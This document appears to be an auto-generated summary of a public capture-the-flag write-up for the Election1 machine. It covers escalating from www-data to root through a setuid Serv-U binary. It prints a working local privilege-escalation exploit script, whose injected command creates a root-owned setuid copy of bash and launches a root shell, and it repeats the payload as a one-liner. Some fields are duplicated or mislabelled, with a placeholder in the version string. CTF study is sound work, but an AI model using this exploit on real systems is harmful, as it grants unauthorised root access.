# Election1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A81CFE824F369AF2`
> Repository: siunam321/CTF-Writeups
> Original path: Proving-Grounds-Play/Election1/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Proving-Grounds-Play/Election1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Who is the best candidate for the role? Author: Love Sharma Released on: Jun 30, 2022 Difficulty: Intermediate Overall difficulty for me: Easy

## Concept

Who is the best candidate for the role? Author: Love Sharma Released on: Jun 30, 2022 Difficulty: Intermediate Overall difficulty for me: Easy

## Objective

Reproduce the documented solution for Election1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- www-data/love to root
- www-data/love to root (command 2)

## Tools

gobuster, sqlmap, curl, netcat, socat, file, cyberchef

## Phases

### analysis: www-data/love to root

Serv-U SUID: Found Serv-U File Server Version {target_ip}. Searchsploit Result: Looks like we can leverage the Serv-U SUID binary to escalate to root! 47173.sh: In the above Bash exploit script, it has the following things: 1. Line 1-4: Checking the /usr/local/Serv-U/Serv-U has SUID bit set or not. If not, exit the script. 2. Line 8: (Exploit part) If the binary has SUID bit set, it'll first launch the Serv-U binary with -prepareinstallation option, then copy /bin/bash to /tmp/sh, change the owner

```bash
if ! test -u "/usr/local/Serv-U/Serv-U"; then
  echo '[-] /usr/local/Serv-U/Serv-U is not setuid root'
  exit 1
fi

echo "[*] Launching Serv-U ..."

/bin/bash -c 'exec -a "\";cp /bin/bash /tmp/sh; chown root /tmp/sh; chmod u+sx /tmp/sh;\"" /usr/local/Serv-U/Serv-U -prepareinstallation'

if ! test -u "/tmp/sh"; then
  echo '[-] Failed'
  /bin/rm "/tmp/sh"
  exit 1
fi

echo '[+] Success:'
/bin/ls -la /tmp/sh

echo "[*] Launching root shell: /tmp/sh"
/tmp/sh -p
```

**Fallback:** If there is no /tmp/sh file, then exit the script, and echo the exploit has failed.

### analysis: www-data/love to root (command 2)

Serv-U SUID: Found Serv-U File Server Version {target_ip}. Searchsploit Result: Looks like we can leverage the Serv-U SUID binary to escalate to root! 47173.sh: In the above Bash exploit script, it has the following things: 1. Line 1-4: Checking the /usr/local/Serv-U/Serv-U has SUID bit set or not. If not, exit the script. 2. Line 8: (Exploit part) If the binary has SUID bit set, it'll first launch the Serv-U binary with -prepareinstallation option, then copy /bin/bash to /tmp/sh, change the owner

```bash
/bin/bash -c 'exec -a "\";cp /bin/bash /tmp/sh; chown root /tmp/sh; chmod u+sx /tmp/sh;\"" /usr/local/Serv-U/Serv-U -prepareinstallation'
```

**Fallback:** If there is no /tmp/sh file, then exit the script, and echo the exploit has failed.

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Proving-Grounds-Play/Election1/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Proving-Grounds-Play/Election1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
